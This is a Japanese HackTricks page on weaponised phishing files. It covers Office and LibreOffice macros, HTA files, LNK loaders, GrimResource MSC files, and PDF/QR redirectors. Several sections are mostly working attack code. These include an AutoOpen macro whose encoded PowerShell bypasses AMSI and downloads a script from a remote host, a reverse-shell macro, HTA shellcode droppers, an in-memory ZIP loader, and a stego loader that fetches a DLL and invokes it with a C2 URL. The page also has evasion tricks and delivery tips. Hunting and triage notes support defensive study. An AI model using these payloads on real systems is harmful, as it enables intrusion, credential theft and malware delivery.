# <span class="translation-source-anchor" id="phishing-files--documents"></span>フィッシングファイルとドキュメント

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Office ドキュメント

Microsoft Word は、ファイルを開く前にファイルデータの検証を行います。データ検証は、OfficeOpenXML 標準に照らしてデータ構造を識別する形で行われます。データ構造の識別中にエラーが発生した場合、解析対象のファイルは開かれません。

通常、マクロを含む Word ファイルには `.docm` 拡張子が使用されます。ただし、ファイル拡張子を変更してファイル名を変更しても、マクロを実行する機能を維持することが可能です。\
たとえば、RTF ファイルは仕様上マクロをサポートしていませんが、DOCM ファイルの拡張子を RTF に変更すると、Microsoft Word で処理され、マクロを実行できるようになります。\
同じ内部構造と仕組みは、Microsoft Office スイートのすべてのソフトウェア（Excel、PowerPoint など）に当てはまります。

次のコマンドを使用して、一部の Office プログラムで実行される拡張子を確認できます。

```bash
assoc | findstr /i "word excel powerp"
```

マクロを含むリモートテンプレートを参照する DOCX ファイル（ファイル – オプション – アドイン – 管理: テンプレート – 設定）も、マクロを「実行」できます。

### <span class="translation-source-anchor" id="external-image-load"></span>外部画像の読み込み

次の場所に移動します: _挿入 --> クイック パーツ --> フィールド_\
_**カテゴリ**: リンクと参照、**フィールド名**: includePicture、**ファイル名または URL**:_ http://<ip>/whatever

![Office ドキュメント - 外部画像の読み込み: 次の場所に移動します: 挿入 -- クイック パーツ -- フィールド](<../../images/image (155).png>)

ドキュメントを作成するのではなく、受信したドキュメントを解析する方法については、[VBA マクロの解析: ジャンクコードと UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms)を参照してください。

### <span class="translation-source-anchor" id="macros-backdoor"></span>マクロによるバックドア

マクロを使用して、ドキュメントから任意のコードを実行できます。

#### <span class="translation-source-anchor" id="autoload-functions"></span>自動読み込み関数

一般的に使われているほど、AV に検出される可能性が高くなります。

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>マクロコードの例

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>セル内のペイロード断片を使用する Excel `Workbook_Open`

`.xlsm` マクロでは、VBA ソース内ではなく、ワークシートのセルにエンコードされた実行ファイルを保持できます。報告された例では、`Workbook_Open` が、空のセルに達するまで `Sheets("Sheet 1").Range("D11")` から下方向に Base64 を連結し、それをデコードして `%ProgramData%` 配下に書き込み、起動するルーチンを呼び出します。マクロを有効にするか、自動実行を許可する必要があります。この抜粋に示されているのはセルの再構成だけであり、デコードやファイル書き込みを行うヘルパーは含まれていません。<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

報告されたルーチンは、`Dir(payload) = ""`の場合にのみファイルを書き込み、起動します。そのパスがすでに存在する場合、以降のオープン時にはどちらの処理もスキップします。<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>メタデータを手動で削除する

**ファイル > 情報 > ドキュメントの検査 > ドキュメントの検査**に移動すると、ドキュメント検査が開きます。**検査**をクリックし、次に**ドキュメントのプロパティと個人情報**の横にある**すべて削除**をクリックします。

#### <span class="translation-source-anchor" id="doc-extension"></span>DOC 拡張子

完了したら、**ファイルの種類**ドロップダウンを選択し、形式を **`.docx`** から **Word 97-2003 `.doc`** に変更します。\
こうするのは、**`.docx`ファイルにはマクロを保存できず**、マクロ有効形式の拡張子 **`.docm`** には**悪いイメージ**が**つきまとう**ためです（たとえば、サムネイルアイコンに大きな`!`が表示され、ウェブ／メールゲートウェイによっては完全にブロックされます）。したがって、この**旧式の`.doc`拡張子が最善の妥協案**です。

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>悪意あるマクロ生成ツール

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**神話的マクロジェネレーター**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>LibreOffice ODTの自動実行マクロ（Basic）

LibreOffice Writerの文書にはBasicマクロを埋め込み、マクロを**ドキュメントを開く**イベントに割り当てることで、ファイルを開いたときに自動実行できます（ツール → カスタマイズ → イベント → ドキュメントを開く → マクロ…）。<sup>[[1]](#references)</sup>シンプルなリバースシェルマクロは次のようになります：

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

文字列内の二重引用符（`""`）に注目してください。LibreOffice Basicでは、文字列としての引用符をエスケープするために使います。そのため、`...==""")`で終わるペイロードでは、内部コマンドとShell引数の両方の括弧が正しく対応します。

送信時のヒント：

- `.odt`形式で保存し、マクロをドキュメントイベントに割り当てて、開いた直後に実行されるようにします。
- `swaks`でメールを送信する場合は、`--attach @resume.odt`を使います（添付ファイルとしてファイル名の文字列ではなくファイルのバイト列を送信するには、`@`が必要です）。これは、検証なしで任意の`RCPT TO`宛先を受け付けるSMTPサーバーを悪用する際に重要です。

## <span class="translation-source-anchor" id="hta-files"></span>HTAファイル

HTAは、**HTMLとスクリプト言語（VBScriptやJScriptなど）を組み合わせた**Windowsプログラムです。ユーザーインターフェースを生成し、ブラウザーのセキュリティモデルによる制約を受けずに「完全に信頼された」アプリケーションとして実行されます。

HTAは **`mshta.exe`** を使って実行されます。通常、**Internet Explorer**とともに**インストール**されるため、**`mshta`はIEに依存します**。そのため、IEがアンインストールされていると、HTAを実行できません。

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>HTMLメール内の偽の添付ファイルカード

HTMLメールでは、実際の添付ファイルを含めずに、メールプロバイダーの標準的な添付ファイルプレビューカードを模倣できます。Talosは、Base64でエンコードされた4つのインラインPNG MIMEパートから再構成されたGmailカードを確認しました。カード全体の表示要素は1つのアンカーで囲まれており、`?m=<target-id>`の受信者値によって受信者ごとの追跡が可能になっていました。リンクは`//`で始まり、`http://`や`https://`ではありませんでした。このプロトコル相対形式はブラウザーが解決しますが、完全修飾URLだけに一致するURL抽出ツールでは見落とされることがあります。<sup>[[11]](#references)</sup>

分析時には、表示された添付ファイル一覧をうのみにせず、未加工のMIMEを調べてください。インライン画像パートがどのようにカードの表示を構成しているかを再構成し、それを囲むアンカーを特定したうえで、URLを抽出する前にプロトコル相対の`href`値を正規化します。<sup>[[11]](#references)</sup>

エンベロープ／ヘッダーの送信者なりすましとDMARCアラインメントのテストについては、[SMTPメールなりすまし対策](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender)をご覧ください。

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>NTLM認証の強制

**リモートからNTLM認証を強制する**方法はいくつかあります。たとえば、ユーザーがアクセスするメールやHTMLに**不可視の画像**を追加できます（HTTP MitMでも可能でしょうか？）。また、**ファイルのアドレス**を被害者に送信し、**フォルダーを開くだけで** **トリガー**される**認証**を発生させることもできます。

**次のページで、これらのアイデアやその他の方法を確認してください。**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM リレー

ハッシュや認証情報を盗めるだけでなく、**NTLMリレー攻撃を実行する**こともできる点を忘れないでください。

- [**NTLMリレー攻撃**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8（NTLMリレーによる証明書取得）**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>`ftp.exe`へのLNKによるローカルコマンドのステージング

ショートカットから、画像拡張子に偽装したテキストのコマンドファイルを使って`ftp.exe -s:icon.ico`を起動できます。<sup>[[12]](#references)</sup> `-s:`オプションはローカルのFTPコマンドを読み込みます。Windows 8以降では、そのファイルはUTF-8でエンコードされている必要があります。<sup>[[13]](#references)</sup> `!`で始まる行は、FTPサーバーにコマンドを送信せずに、`cmd /c`を通じてローカルコマンドを実行します。このローカル実行経路では、FTP接続は必要ありません。<sup>[[14]](#references)</sup>報告された一連の手口では、FTPスクリプトから2つ目のコマンドファイルが実行されました。`!`を含む行全体が重要です。`!more res.ico`だけではファイルを表示するにとどまりますが、パイプで`cmd`に渡すと、その内容が実行されます。<sup>[[12]](#references)[[14]](#references)</sup>

同じ一連の手口では、更新ごとに新しい実行ファイルをインストールする代わりに、書き込み可能なコマンドファイルを定期タスクで再読み込みしていました。タスクのアクションは`conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`で、ファイルには実行時に指示を取得するコマンドが含まれていました。関連する別の手法では、スケジュール実行の前に置き換え用のコマンドファイルをダウンロードしていました。タスクの実行時にファイルが存在し、読み取り可能である必要があります。`conhost`によって、タスクに設定されたユーザートークンより高い権限で実行されることはありません。<sup>[[12]](#references)</sup>タスクの仕組みについては、[スケジュールされたタスクの実行](../../windows-hardening/lateral-movement/atexec.md)を参照してください。

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>隠しMSIと偽装文書を含むVHDXショートカット

マウントしたVHDXでは、同じボリューム内にMSIと偽装用のスプレッドシートを隠しつつ、目に見えるLNKを表示できます。報告された一連の手口では、LNKから`cmd.exe /c Visa_Details.msi & Attachment-2.xls`を実行していました。`&`区切りにより、インストーラーのコマンドが失敗しても偽装文書が開きます。文書が開いたからといって、インストールが成功した証拠にはなりません。これは[MSIカスタムアクションの実行](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md)を利用した配布方法の一種であり、それ自体がMSIによる権限昇格を意味するわけではありません。<sup>[[12]](#references)</sup>

このMSIでは、`CustomAction.Type` **194**は、`Binary`テーブルに格納されたEXE（**2**）に、戻りコードを無視するフラグ（**64**）と非同期実行フラグ（**128**）を組み合わせています。**64 + 128**の組み合わせでは、Windows InstallerはEXEの終了を待ちません。128フラグだけの場合は、シーケンスの最後まで待機します。<sup>[[15]](#references)[[16]](#references)</sup>埋め込みEXEが実行されたと判断する前に、アクションの`Source`を`Binary`テーブルと照合し、`InstallExecuteSequence`内での配置を確認してください。埋め込みEXEが実行されたと判断する前に確認してください。<sup>[[12]](#references)[[15]](#references)</sup> [WebDAV UNCパスを使ってリモートMSIを配布することもできます](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path)が、これは別の侵入経路です。

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>LNKローダー + ZIP埋め込みペイロード（ファイルレスチェーン）

非常に効果的なキャンペーンでは、正規の偽装文書（PDF/DOCX）2つと悪意のある .lnk を含む ZIP が配信されます。仕掛けは、実際の PowerShell ローダーが一意のマーカーの後ろにある ZIP の生バイト列内に保存されており、.lnk がそこから切り出して完全にメモリ上で実行することです。<sup>[[2]](#references)</sup>

.lnk の PowerShell ワンライナーで実装される一般的な流れ：

1) 一般的なパス（Desktop、Downloads、Documents、%TEMP%、%ProgramData%、および現在の作業ディレクトリの親）から元の ZIP を探します。
2) ZIP のバイト列を読み込み、ハードコードされたマーカー（例：xFIQCV）を見つけます。マーカー以降のすべてが埋め込み PowerShell ペイロードです。
3) ZIP を %ProgramData% にコピーしてそこに展開し、正規のファイルに見せかけるために偽装用の .docx を開きます。
4) 現在のプロセスで AMSI を回避します：`[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) 次のステージの難読化を解除し（例：すべての # 文字を削除）、メモリ上で実行します。

埋め込みステージを切り出して実行する PowerShell のコード骨格の例：

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

説明
- 配信では、信頼性の高い PaaS サブドメイン（例：*.herokuapp.com）が悪用されることが多く、ペイロードへのアクセスを制限する場合もあります（IP/UA に応じて無害な ZIP を配信）。
- 次のステージでは、base64/XOR で暗号化されたシェルコードを復号し、Reflection.Emit + VirtualAlloc で実行することがよくあります。これによりディスク上の痕跡を最小限に抑えます。

同じチェーンで使用される永続化手法
- Microsoft Web Browser コントロールの COM TypeLib ハイジャックにより、IE/Explorer やこれを埋め込んだアプリがペイロードを自動的に再起動します。<sup>[[2]](#references)[[4]](#references)</sup>詳細とすぐに使えるコマンドはこちら：

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- アーカイブデータの末尾に ASCII マーカー文字列（例：xFIQCV）が追加された ZIP ファイル。
- 親フォルダーやユーザーフォルダーを列挙して ZIP を探し、偽装文書を開く .lnk。
- `[System.Management.Automation.AmsiUtils]::amsiInitFailed` による AMSI の改変。
- 信頼された PaaS ドメインでホストされたリンクで終わる、長期間続く業務関連のメールスレッド。

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>LNK による偽装文書の先行表示 → タスクスケジューラによる永続化 → 信頼された CPL のサイドローディング

繰り返し見られるもう一つのパターンは、**文書を装った `.lnk`** が無害な誘い文句をすぐに開く一方で、バックグラウンドでは本物のチェーンを準備するものです。<sup>[[3]](#references)</sup>

確認された手順：
1. ショートカットは**PDFを装い**、`conhost.exe` などのプロキシを使って難読化された PowerShell ダウンローダーを起動します。
2. PowerShell は明白なトークン（`iw''r`、`g''c''i`、`r''e''n`、`c''p''i`、`&(g''cm sch*)`）を分割するため、`iwr`、`gci`、`ren`、`cpi`、`schtasks` を探す単純な検知ではコマンドを見逃します。
3. ステージャーは**まず偽装文書をダウンロードし**、被害者向けにそれを開いてから、バックグラウンドで悪意のあるファイルを再構成します。
4. ペイロードは**偽装用の拡張子**を付けて保存し、後からダミー文字を取り除いて名前を変更することで、明白な`.exe` / `.cpl`ファイルの出現を遅らせることがあります。
5. ユーザーが書き込み可能なパスから信頼されたホストバイナリを起動する、**分単位のスケジュールタスク**によって永続化します。

このパターンから得られる、最小限のハンティングの手掛かり：

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

認識しておくと役立つステージング構成：
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` または `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>第2段階が隠密性に優れている理由

Rapid7のケーススタディでは、スケジュールタスクが`C:\Users\Public\`から **`Fondue.exe`** を繰り返し起動していました。**`APPWIZ.cpl`** がその隣に配置され、**`RunFODW`** をエクスポートしていたため、信頼されたMicrosoftバイナリは正規のシステムコピーではなく、攻撃者のCPLをサイドロードしました。

その後、CPLは次の処理を行います：
- `C:\Windows\Tasks\editor.dat`から**AES-256-CBC**のデータを読み取る
- **Windows CNG / `bcrypt.dll`** を使って復号する
- 実行可能メモリを確保し、復号したシェルコードをコピーする
- シェルコードのポインターを **`EnumUILanguagesW`** のコールバックとして渡し、間接的に実行する

最後の手順は別途ハンティングする価値があります。マルウェアは直接的な`((void(*)())buf)()`ジャンプを避け、代わりに**コールバックを受け取る正規のWinAPI**を悪用して実行を移すことがよくあります。

このキャンペーンで復号されたペイロードは**Donut**シェルコードで、最終PEを完全にメモリ上にマッピングし、実行を引き継ぐ前に現在のプロセス内で**AMSI/WLDP/ETW**にパッチを適用しました。サイドローディングとメモリ常駐型の後処理について詳しくは、こちらを参照してください：

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

実践的なハンティングの着眼点：
- `.lnk`が`powershell.exe`または`conhost.exe`を起動し、その後、ユーザーに見えるデコイ文書が表示される。
- **`C:\Users\Public\`** への短時間のダウンロード後、意味のない拡張子から直ちに名前が変更される。
- `GoogleErrorReport`のような目立たない名前のスケジュールタスクが、**ユーザーが書き込み可能なディレクトリ**から実行される。
- 信頼されたバイナリが、同じ非システムディレクトリから **`.cpl` / `.dll`** ファイルを読み込む。
- **`C:\Windows\Tasks\`** 配下に書き込まれたBase64テキストのデータが、その後サイドロードされたモジュールによって読み取られる。

ローカルでCPLをサイドロードする代わりに、アプレットを直接リモートから読み込む方法については、[WebDAV経由でのコントロール パネル アプレット](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav)を参照してください。

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>画像内のステガノグラフィー区切りペイロード（PowerShellステージャー）

最近のローダーチェーンでは、難読化されたJavaScript/VBSが配信され、Base64のPowerShellステージャーをデコードして実行します。このステージャーは画像（多くの場合GIF）をダウンロードします。画像には、固有の開始・終了マーカーの間にプレーンテキストとして隠された、Base64エンコード済みの.NET DLLが含まれています。スクリプトはこれらの区切り文字（実際に確認された例: «<<sudo_png>> … <<sudo_odt>>>»）を検索し、その間のテキストを抽出してバイト列にBase64デコードし、アセンブリをメモリ内に読み込んで、既知のエントリメソッドをC2 URLとともに呼び出します。<sup>[[5]](#references)</sup>

ワークフロー
- ステージ1: アーカイブ内のJS/VBSドロッパー → 埋め込まれたBase64をデコード → -nop -w hidden -ep bypassを指定してPowerShellステージャーを起動。
- ステージ2: PowerShellステージャー → 画像をダウンロードし、マーカーで区切られたBase64を切り出して、.NET DLLをメモリ内に読み込み、そのメソッド（例: VAI）をC2 URLとオプションを渡して呼び出す。
- ステージ3: ローダーが最終ペイロードを取得し、通常はプロセスホロウイングを使って信頼されたバイナリ（一般的にはMSBuild.exe）に注入します。<sup>[[7]](#references)[[8]](#references)</sup>プロセスホロウイングと、信頼されたユーティリティを介したプロキシ実行について詳しくはこちら:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

画像からDLLを切り出し、メモリ内で.NETメソッドを呼び出すPowerShellの例:

<details>
<summary>PowerShellによるステガノグラフィーペイロードの抽出と読み込み</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

説明
- これはATT&CK T1027.003（ステガノグラフィー/マーカー隠蔽）に該当します。<sup>[[6]](#references)</sup>マーカーはキャンペーンごとに異なります。
- アセンブリを読み込む前に、AMSI/ETWのバイパスと文字列の難読化解除が一般的に行われます。
- ハンティング: ダウンロードされた画像を既知の区切り文字でスキャンし、画像にアクセスして直後にBase64の塊をデコードするPowerShellを特定します。

ステガノグラフィーツールと切り出し技法も参照:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>JS/VBSドロッパー → Base64によるPowerShellステージング

繰り返し見られる初期ステージは、アーカイブに含まれて配信される小さく高度に難読化された`.js`または`.vbs`ファイルです。その唯一の目的は、埋め込まれたBase64文字列をデコードし、`-nop -w hidden -ep bypass`を指定してPowerShellを起動し、HTTPS経由で次のステージを開始することです。<sup>[[5]](#references)</sup>

基本的な処理の流れ（概要）:
- 自身のファイル内容を読み取る
- ゴミ文字列の間にあるBase64の塊を特定する
- ASCII形式のPowerShellにデコードする
- `wscript.exe`/`cscript.exe`から`powershell.exe`を呼び出して実行する

ハンティングの手がかり
- アーカイブ内のJS/VBS添付ファイルが、コマンドラインに`-enc`/`FromBase64String`を含む`powershell.exe`を起動する。
- ユーザーの一時パスから`wscript.exe`が`powershell.exe -nop -w hidden`を起動する。

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>実行コンテナとしてのMSCドキュメント（GrimResource）

Microsoft Management Consoleファイル（`.msc`）は、通常`mmc.exe`で開くXMLコンソール定義です。**GrimResource**は、古いXSSプリミティブを含む`apds.dll`リソースへの`StringTable`参照を悪用します。そのため、ユーザーが細工されたコンソールを開くと、JavaScriptが`mmc.exe`内で実行されます。観測されたサンプルでは、`transformNode`ベースの難読化と**DotNetToJScript**を組み合わせ、通常のOfficeマクロ経路を使わずに.NETペイロードをインスタンス化していました。<sup>[[9]](#references)</sup>

静的トリアージでは、信頼できないMSCをテキストとして扱い、**絶対に**ダブルクリックしないでください。<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

高いシグナル性を持つ実行時の着目点は、`mmc.exe`によるCLRまたはスクリプトコンポーネントの読み込み、ネットワーク接続の確立、`powershell.exe`、`cmd.exe`、`wscript.exe`、`cscript.exe`、`mshta.exe`、`rundll32.exe`、または予期しない実行ファイルの起動です。この形式自体は正規のものなので、すべてのMSCをブロックするのではなく、**送信元 + 不審なXML/スクリプト内容 + `mmc.exe`の挙動**を相関させて検知する必要があります。<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>PDF/QRリダイレクターとペイロード配信の条件分岐

PDFは、悪用可能な脆弱性がなくても攻撃に利用できます。最近のキャンペーンでは、無害に見える文書に**QRコードまたは一般的なリンク**を配置し、ブラウザーのセッションをメールの保護機能の外へ誘導して、宛先を受信者のメールアドレスに合わせて個別化します。Microsoftは、QRコードのURLが受信者ごとに異なり、RaccoonO365の認証情報窃取インフラにつながる2025年のPDFを報告しました。並行する別の攻撃チェーンでは、IPアドレスや環境に応じた判定により、選別された訪問者にはJavaScript/MSIへの経路を返す一方、スキャナーや許可されていないクライアントには無害なPDFを返していました。<sup>[[10]](#references)</sup>

PDF内の操作と、レンダリングしたQRコードの両方をトリアージしてください。QRコードは抽出可能な画像として保存されず、ベクター描画されている場合があるため、埋め込み画像の抽出に加えて、すべてのページをラスタライズしてください。

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

隔離された分析システムから、認証せずにデコードした遷移先とリダイレクトを調査してください。有用なハンティングの特徴には、メール本文がほぼ空でQRコードのみを含むPDF、クエリパラメーターに埋め込まれた受信者のメールアドレス、信頼性の高いホスティングサービスを経由する複数のリダイレクト、IPアドレス、地理的位置、Cookie、リファラー、ユーザーエージェントに応じて異なるコンテンツが返されることなどがあります。単一のサンドボックスによる取得ではおとりしか受信できない場合があるため、制御されたプロファイルを使ってリクエストを比較してください。<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>NTLMハッシュを窃取するWindowsファイル

**NTLM認証情報を窃取する場所**についてのページをご確認ください。

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [HTB Job – LibreOfficeマクロ → IIS Webシェル → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – ZipLineキャンペーン：米国企業を標的とした巧妙なフィッシング攻撃](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Malware à la Mode：Chinaをテーマにしたローダーチェーンを通じてDropping Elephantの手口を追跡](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [TypeLibの乗っ取り – 新たなCOM永続化手法（CICADA8）](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – PhantomVAIローダー、多種多様な情報窃取マルウェアを配信](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – ステガノグラフィ（T1027.003）](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – プロセスのハロウイング（T1055.012）](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – 信頼された開発者ユーティリティのプロキシ実行：MSBuild（T1127.001）](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource：初期アクセスと回避にMicrosoft Management Consoleを利用](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Microsoft Security Blog – 脅威アクターが納税シーズンに便乗し、税金をテーマにしたフィッシングキャンペーンを展開](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
